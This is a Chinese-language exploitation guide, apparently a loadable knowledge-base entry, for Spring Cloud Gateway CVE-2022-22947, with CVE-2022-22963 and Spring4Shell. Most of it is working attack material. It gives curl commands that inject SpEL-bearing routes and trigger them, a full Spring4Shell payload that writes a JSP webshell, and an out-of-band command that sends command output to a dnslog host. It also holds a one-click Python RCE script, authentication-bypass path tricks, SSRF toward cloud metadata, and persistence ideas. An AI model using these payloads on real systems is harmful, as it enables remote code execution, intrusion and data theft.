---
title: Spring Cloud Gateway 漏洞利用
categories: ["web"]
topics: ["Actuator 暴露", "CVE-2022-22947 SpEL 注入", "CVE-2022-22963", "Spring4Shell", "路由过滤器 payload"]
signals: ["actuator/gateway", "spring.cloud.gateway", "SpEL", "CVE-2022-22947", "spring-cloud-gateway"]
load_when: 目标暴露 Actuator 且路径含 gateway，或需要在 Spring Cloud Gateway / Spring MVC 场景区分 SpEL 注入、函数式路由表达式注入与 Spring4Shell 时加载
---

# Spring Cloud Gateway 漏洞利用

> **适用版本**：Spring Cloud Gateway 3.1.0 及以下、3.0.6 及以下（CVE-2022-22947）；Spring Cloud Function 3.1.5 / 3.2.0–3.2.2（CVE-2022-22963）；Spring Framework 5.3.0–5.3.17、5.2.0–5.2.19（CVE-2022-22965）
> **最后更新**：2026-12-06
> **覆盖**：Actuator 暴露面与 `/actuator/gateway/routes` 注入 SpEL、CVE-2022-22947 完整利用链、CVE-2022-22963 与 Spring4Shell 的边界区分、路由过滤器 payload 结构
> **参考**：Spring 官方安全公告、CVE 详情、多篇利用分析

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

第一信号：`/actuator` 可访问，且 `/actuator/gateway/routes` 返回路由 JSON 数组；或响应头/错误页出现 `spring-cloud-gateway`、`Reactor Netty`、`X-Application-Context`。

5 分钟命令清单：

```bash
# 1. Actuator 暴露面
for e in actuator actuator/health actuator/env actuator/gateway/routes actuator/gateway/globalfilters actuator/mappings; do
  echo "== /$e"; curl -s -o /dev/null -w '%{http_code}\n' http://target/$e; done

# 2. 确认 gateway 路由端点可读写
curl -s http://target/actuator/gateway/routes | head -c 800

# 3. 判断是否 Spring Cloud Function（CVE-2022-22963）
curl -si -X POST http://target/functionRouter -H 'spring.cloud.function.routing-expression: T(java.lang.Runtime).getRuntime().exec("id")' -d 'test'

# 4. 判断 Spring4Shell（CVE-2022-22965）
curl -si http://target/ -H 'suffix: %>//' -H 'c1: Runtime' -H 'c2: <%' -H 'DNT: 1' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'class.module.classLoader.resources.context.parent.pipeline.first.pattern=%25%7Bc2%7Di%20if(%22j%22.equals(request.getParameter(%22pwd%22)))%7B%20java.io.InputStream%20in%20%3D%20%25%7Bc1%7Di.getRuntime().exec(request.getParameter(%22cmd%22)).getInputStream()%3B%20int%20a%20%3D%20-1%3B%20byte%5B%5D%20b%20%3D%20new%20byte%5B2048%5D%3B%20while((a%3Din.read(b))!%3D-1)%7B%20out.println(new%20String(b))%3B%20%7D%20%7D%20%25%7Bsuffix%7Di&class.module.classLoader.resources.context.parent.pipeline.first.suffix=.jsp&class.module.classLoader.resources.context.parent.pipeline.first.directory=webapps/ROOT&class.module.classLoader.resources.context.parent.pipeline.first.prefix=shell&class.module.classLoader.resources.context.parent.pipeline.first.fileDateFormat='
```

| 现象 | 推断 |
| --- | --- |
| `/actuator` 返回 `_links` 且含 `gateway` | Actuator 全开，CVE-2022-22947 可直接打 |
| `/actuator/gateway/routes` 返回 404 但 `/actuator` 有 gateway 链 | 端点被单独关闭，尝试 `/actuator/gateway/refresh` 或其他 profile |
| `/actuator/env` 200 | 可读配置，辅助确认版本与依赖 |
| `/functionRouter` 返回 404 | 非 Spring Cloud Function 应用，排除 CVE-2022-22963 |
| 返回头 `Server: Reactor Netty` | Spring WebFlux 系，Gateway 家族可能性高 |
| 响应体含 `Whitelabel Error Page` + `spring-boot` | Spring Boot MVC，优先考虑 Spring4Shell |
| `/actuator/gateway/routes` 返回 401 | 有安全配置，需先绕认证或找内部端口 |

## 核心知识点

### Actuator 暴露面与 gateway 端点

Spring Boot Actuator 默认只暴露 `health`、`info`，但 CTF 与大量生产环境配置为 `management.endpoints.web.exposure.include=*`。Gateway 相关端点：

| 端点 | 方法 | 作用 |
| --- | --- | --- |
| `/actuator/gateway/routes` | GET | 列出所有路由（含 filters、predicates 定义） |
| `/actuator/gateway/routes/{id}` | GET | 单条路由详情 |
| `/actuator/gateway/routes/{id}` | POST | **新增路由**（CVE-2022-22947 入口） |
| `/actuator/gateway/routes/{id}` | DELETE | 删除路由 |
| `/actuator/gateway/refresh` | POST | 刷新路由缓存，使新增路由生效 |
| `/actuator/gateway/globalfilters` | GET | 全局过滤器列表，可看 `SpEL` 相关类 |
| `/actuator/gateway/routefilters` | GET | 可用的 GatewayFilterFactory 列表 |

**已验证**：新增路由后必须调用 `/actuator/gateway/refresh`，否则过滤器不会实例化，SpEL 不会执行。

### CVE-2022-22947：路由注入 SpEL

根因：`ShortcutConfigurable` 在解析 filter 参数时，对 `#{}` 包裹的表达式调用 `SpelExpressionParser` 求值（`GatewayEvaluationContext`），且 `RouteDefinitionRouteLocator` 在 refresh 时构造过滤器链会触发。攻击者通过 POST 新增一条含 `AddResponseHeaderGatewayFilterFactory` 的路由，把 SpEL 塞进 `args` 的 value 里，refresh 时执行。

关键约束：
- 版本：Spring Cloud Gateway ≤ 3.1.0、≤ 3.0.6；Spring Cloud Gateway 在 3.1.1/3.0.7 修复（`ShortcutConfigurable` 移除了 SpEL 支持）。
- 必须能 POST `/actuator/gateway/routes/{id}` 并 POST `/actuator/gateway/refresh`。
- SpEL 表达式在请求体 JSON 中以 `${...}` 或 `#{...}` 形式出现；实际生效写法是 `${...}`（`ShortcutConfigurable` 用 `#{...}` 时部分版本不解析）。**需实测**：不同版本对 `#{}` 与 `${}` 的解析差异较大，建议两种都试。

### CVE-2022-22963：Spring Cloud Function SpEL

根因：`spring.cloud.function.routing-expression` 请求头被 `RoutingFunction` 当作 SpEL 表达式求值。端点通常是 `/functionRouter`。影响 Spring Cloud Function 3.1.5、3.2.0–3.2.2。与 Gateway 无关，但常在同一套微服务里出现。

关键区别：CVE-2022-22963 是**请求头注入 + 每次请求即时求值**，无需新增路由；CVE-2022-22947 是**配置注入 + refresh 后求值**。排查时应先判断应用是不是 Gateway（有 `/actuator/gateway/*`），再判断有没有 `/functionRouter`。

### Spring4Shell（CVE-2022-22965）边界区分

根因：Spring MVC 的 `DataBinder` 在 `WebDataBinder` 允许的情况下可以通过 `class.module.classLoader.*` 访问 `AccessLogValve` 并写入 JSP。**只影响**：JDK 9+、Spring MVC（非 WebFlux）、以 WAR 部署在 Tomcat 上、`spring-beans` 5.3.0–5.3.17 / 5.2.0–5.2.19。

与 Gateway 的边界：
- Gateway 基于 WebFlux，**不受** Spring4Shell 影响（没有 `DataBinder` 路径穿越面）。
- Spring4Shell 不依赖 Actuator，攻击面是任意带 `@ModelAttribute` 绑定的控制器。
- 两者的共同点是 SpEL/表达式语言，但 Spring4Shell 实际利用的是 `ClassLoader` 属性链，不是 SpEL 求值。

| 维度 | CVE-2022-22947 | CVE-2022-22963 | CVE-2022-22965 |
| --- | --- | --- | --- |
| 组件 | Spring Cloud Gateway | Spring Cloud Function | Spring MVC |
| 入口 | Actuator 路由 POST | `routing-expression` 头 | 表单参数 `class.module.*` |
| 求值时机 | refresh 后 | 每次请求 | 参数绑定期 |
| 需要 Actuator | 是 | 否 | 否 |
| 需要 Tomcat WAR | 否 | 否 | 是 |
| 影响 WebFlux | 是 | 是 | 否 |
| 修复版本 | 3.1.1 / 3.0.7 | 3.1.6 / 3.2.3 | 5.3.18 / 5.2.20 |

### 路由过滤器 payload 结构

POST `/actuator/gateway/routes/{id}` 的 body 是 `RouteDefinition`：

```json
{
  "id": "evil",
  "predicates": [
    {"name": "Path", "args": {"_genkey_0": "/evil/**"}}
  ],
  "filters": [
    {"name": "AddResponseHeader", "args": {"name": "X-Result", "value": "#{T(java.lang.Runtime).getRuntime().exec('id')}"}}
  ],
  "uri": "http://example.com",
  "order": 0
}
```

字段说明：
- `predicates[].args` 的 key 通常为 `_genkey_0`、`_genkey_1`，由 `ShortcutConfigurable` 按参数顺序生成；值即匹配路径。
- `filters[].args` 的 value 是 SpEL 求值点。`AddResponseHeader` 的 `value`、`RewritePath` 的 `replacement`、`SetStatus` 的 `status` 都可能被求值，`value` 最常用。
- `uri` 必须合法（`http://`、`lb://`、`forward://`），否则路由创建失败。
- 触发执行：`POST /actuator/gateway/refresh`。之后即使不加 `X-Result`，SpEL 已在过滤器构造时执行。

## 攻击链与解题流程

### Step 1 — 确认 Actuator 与版本

**目的**：确认 `/actuator/gateway/routes` 可读写，并推断版本是否在影响范围。
**命令**：

```bash
curl -s http://target/actuator | jq .
curl -s http://target/actuator/gateway/routes | jq 'length'
curl -s http://target/actuator/info
curl -s http://target/actuator/env | grep -iE 'gateway|spring-cloud' | head
```

**前提**：Actuator 暴露。
**失败分支**：`/actuator` 404 → 扫常见前缀 `/manage`、`/management`、`/actuator/`（末尾斜杠）、内部端口；401 → 找认证绕过（`/actuator/health` 常匿名放行，其他端点未必）。

### Step 2 — 新增恶意路由

**目的**：写入含 SpEL 的 filter 定义。
**命令**：

```bash
curl -s -X POST http://target/actuator/gateway/routes/evil \
  -H 'Content-Type: application/json' \
  -d '{
    "id":"evil",
    "predicates":[{"name":"Path","args":{"_genkey_0":"/evil/**"}}],
    "filters":[{"name":"AddResponseHeader","args":{"name":"X-Result","value":"#{T(java.lang.Runtime).getRuntime().exec(\"id\")}"}}],
    "uri":"http://example.com",
    "order":0
  }' -w '\n%{http_code}\n'
```

**前提**：端点可 POST。
**失败分支**：405 → 端点只读，考虑读现有路由找敏感信息或转其他 CVE；400 且报 `Unable to find GatewayFilterFactory with name ...` → filter 名拼写错（正确名不带 `GatewayFilterFactory` 后缀）；500 → `uri` 非法或 predicate args 缺 key。

### Step 3 — 触发 SpEL 执行

**目的**：让 refresh 重新构造过滤器链，执行表达式。
**命令**：

```bash
curl -s -X POST http://target/actuator/gateway/refresh -w '\n%{http_code}\n'
# 确认路由已挂载
curl -s http://target/actuator/gateway/routes | jq '.[] | select(.route_id=="evil")'
```

**前提**：路由创建成功。
**失败分支**：refresh 200 但无执行 → SpEL 语法错误（`#{}` vs `${}`）、或目标版本已修复；用带外 DNS 验证：`#{T(java.net.InetAddress).getByName("x.dnslog.cn")}`。

### Step 4 — 命令执行与回显

**目的**：拿到命令输出（无回显场景需外带或写文件）。
**命令**：

```bash
# 外带
curl -s -X POST http://target/actuator/gateway/routes/evil2 -H 'Content-Type: application/json' -d '{
 "id":"evil2","predicates":[{"name":"Path","args":{"_genkey_0":"/e2/**"}}],
 "filters":[{"name":"AddResponseHeader","args":{"name":"X","value":"#{new String(T(java.lang.Runtime).getRuntime().exec(new String[]{\"bash\",\"-c\",\"curl http://x.dnslog.cn/$(id -u)\"}).getInputStream().readAllBytes())}"}}],
 "uri":"http://example.com","order":0}'
curl -s -X POST http://target/actuator/gateway/refresh
```

**前提**：可出网或可写 web 目录。
**失败分支**：`readAllBytes` 在 JDK 8 不存在 → 改 `new java.util.Scanner(...).useDelimiter("\\A").next()`；无出网 → 写文件到 `webapps/ROOT/x.jsp` 再访问。

### Step 5 — 清理与持久化评估

**目的**：删除恶意路由，评估是否可留内存马。
**命令**：

```bash
curl -s -X DELETE http://target/actuator/gateway/routes/evil
curl -s -X POST http://target/actuator/gateway/refresh
curl -s http://target/actuator/gateway/routes | jq '.[].route_id'
```

**前提**：已有写权限。
**失败分支**：DELETE 405 → 手工覆盖为无害路由；路由随 refresh 消失但 SpEL 已执行 → 说明是瞬时执行，无法做持久化路由马，需转向文件写入。

## 常见变体与绕过

- **SpEL 写法变体**：`#{...}`、`${...}`、`T(...)` 被过滤时用 `T(java.lang.Runtime).getRuntime()` 的反射等价物、`new ProcessBuilder(...)`、`ScriptEngineManager`。
- **filter 名选择**：`AddResponseHeader`（`value` 求值）、`RewritePath`（`replacement` 求值）、`SetStatus`、`MapRequestHeader`；不同版本可利用的 filter 有差异。
- **Actuator 路径变形**：`/actuator/gateway/routes/`、`//actuator/gateway/routes`、`/actuator/../actuator/gateway/routes`、`;` 矩阵参数。
- **认证绕过**：Spring Security 对 `/actuator/**` 的匹配与 `PathPattern` 规范化差异；`/actuator/gateway/routes/%2e%2e` 类编码。
- **CVE-2022-22963 组合**：同一应用同时有 Gateway 与 Function 时，先用 `/functionRouter` 快速验证 SpEL 可用性，再用 Gateway 路由做持久化。
- **CVE-2022-22965 误判**：WebFlux 应用打 Spring4Shell payload 永远无效，先确认 `Server` 头与是否 Tomcat WAR。
- **内网横向**：路由注入后可添加 `lb://` 指向内部服务，做 SSRF/内网探测。

## 工具与脚本模板

### 依赖与版本

| 组件 | 受影响版本 | 修复版本 | 利用条件 |
| --- | --- | --- | --- |
| spring-cloud-gateway | ≤ 3.1.0, ≤ 3.0.6 | 3.1.1 / 3.0.7 | Actuator gateway 端点可读写 |
| spring-cloud-function | 3.1.5, 3.2.0–3.2.2 | 3.1.6 / 3.2.3 | `/functionRouter` 可达 |
| spring-framework | 5.3.0–5.3.17, 5.2.0–5.2.19 | 5.3.18 / 5.2.20 | Tomcat WAR + JDK 9+ |
| Spring Boot Actuator | 任意 | — | 暴露 gateway 端点 |

### 模板 A：CVE-2022-22947 一键利用

```python
#!/usr/bin/env python3
# cve_2022_22947.py — Spring Cloud Gateway Actuator SpEL RCE
import json, sys, requests, urllib3
urllib3.disable_warnings()

def exploit(base, cmd):
    rid = "pwn"
    body = {
        "id": rid,
        "predicates": [{"name": "Path", "args": {"_genkey_0": f"/{rid}/**"}}],
        "filters": [{
            "name": "AddResponseHeader",
            "args": {"name": "X-Result",
                     "value": "#{new String(T(java.lang.Runtime).getRuntime()"
                              f".exec(new String[]{{\"bash\",\"-c\",\"{cmd}\"}})"
                              ".getInputStream().readAllBytes())}"}
        }],
        "uri": "http://example.com",
        "order": 0,
    }
    s = requests.Session(); s.verify = False; s.trust_env = False
    r1 = s.post(f"{base}/actuator/gateway/routes/{rid}", json=body, timeout=10)
    print("[create]", r1.status_code, r1.text[:200])
    r2 = s.post(f"{base}/actuator/gateway/refresh", timeout=10)
    print("[refresh]", r2.status_code, r2.text[:200])
    r3 = s.get(f"{base}/actuator/gateway/routes/{rid}", timeout=10)
    print("[read]", r3.status_code, r3.text[:800])
    s.delete(f"{base}/actuator/gateway/routes/{rid}", timeout=10)
    s.post(f"{base}/actuator/gateway/refresh", timeout=10)

if __name__ == "__main__":
    exploit(sys.argv[1].rstrip("/"), sys.argv[2] if len(sys.argv) > 2 else "id")
```

### 模板 B：端点探测清单

```bash
#!/usr/bin/env bash
# gateway_triage.sh — 快速判断目标属于哪条链
BASE="${1%/}"
probe(){ printf '%-46s %s\n' "$1" "$(curl -s -o /dev/null -w '%{http_code}' --max-time 5 "$BASE$1")"; }

for p in /actuator /actuator/health /actuator/env /actuator/gateway/routes \
         /actuator/gateway/globalfilters /actuator/gateway/routefilters \
         /functionRouter /manage/actuator/gateway/routes; do probe "$p"; done

echo "--- headers ---"
curl -sI --max-time 5 "$BASE/" | grep -iE 'server|x-application-context|spring'
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 忘记 refresh | POST 路由 200 但无任何执行 | `curl -X POST .../gateway/refresh` 后重读 routes 确认 `evil` 存在 |
| filter 名带后缀 | 400 `Unable to find GatewayFilterFactory` | 用 `AddResponseHeader` 而非 `AddResponseHeaderGatewayFilterFactory` |
| SpEL 用 `#{}` 无效 | SpEL 语法错或静默失败 | 改 `${...}`；先发 `#{T(java.net.InetAddress).getByName("dnslog")}` 验证求值面 |
| `uri` 非法 | 500，路由未创建 | 用 `http://example.com` 或 `forward:/` |
| JDK 8 无 `readAllBytes` | `NoSuchMethodError` | 改 `new java.util.Scanner(stream).useDelimiter("\\A").next()` |
| 打 Spring4Shell 到 WebFlux | 无效且无报错 | 看 `Server: Reactor Netty` / 是否有 `/actuator/gateway`，WebFlux 直接排除 |
| 版本已修复 | 路由创建成功但 SpEL 不执行 | `/actuator/env` 读 `spring-cloud-gateway` 版本；≥3.1.1 排除 22947 |

## 进阶方向

- **路由内存马**：利用 Gateway 路由 + `RewritePath` 做持久化转发，或结合 `MethodRoutePredicate` 做条件触发。
- **Actuator 与其他端点组合**：`/actuator/env` POST 改配置（Spring Boot 2.x 的 `env` 写）、`/actuator/restart`、`/actuator/heapdump` 提取密钥。
- **Spring Cloud Function 深挖**：`FunctionRouter` 的其他 header（`spring.cloud.function.definition`）与 SpEL 组合。
- **Spring4Shell 变体**：非 Tomcat 容器（如 `catalina` 之外的 `log4j` 阀）与 `class.module.classLoader` 的其他属性链。
- **网关层 SSRF**：通过路由定义的 `uri` 指向云元数据（169.254.169.254）或内网服务。
- **静态检测**：审计 `ShortcutConfigurable`、`RouteDefinitionRouteLocator` 与 Actuator 暴露配置（`management.endpoints.web.exposure.include`）。

## 参考来源

1. CVE-2022-22947 Detail (NVD) — https://nvd.nist.gov/vuln/detail/CVE-2022-22947（访问于 2026-12-06）
2. Spring Cloud Gateway 官方安全公告 — https://spring.io/security/cve-2022-22947（访问于 2026-12-06）
3. CVE-2022-22963 Detail (NVD) — https://nvd.nist.gov/vuln/detail/CVE-2022-22963（访问于 2026-12-06）
4. Spring Framework CVE-2022-22965 公告 — https://spring.io/security/cve-2022-22965（访问于 2026-12-06）
5. Spring Boot Actuator Endpoints 文档 — https://docs.spring.io/spring-boot/docs/current/reference/html/actuator.html（访问于 2026-12-06）
6. Spring Cloud Gateway 参考文档 — https://docs.spring.io/spring-cloud-gateway/docs/current/reference/html/（访问于 2026-12-06）
7. CVE-2022-22947 漏洞分析与复现 — https://paper.seebug.org/1832/（访问于 2026-12-06）
8. Spring4Shell 技术分析 — https://www.lunasec.io/docs/blog/spring-rce-vulnerabilities/（访问于 2026-12-06）
9. Spring Cloud Gateway Actuator 利用总结 — https://xz.aliyun.com/t/11004（访问于 2026-12-06）
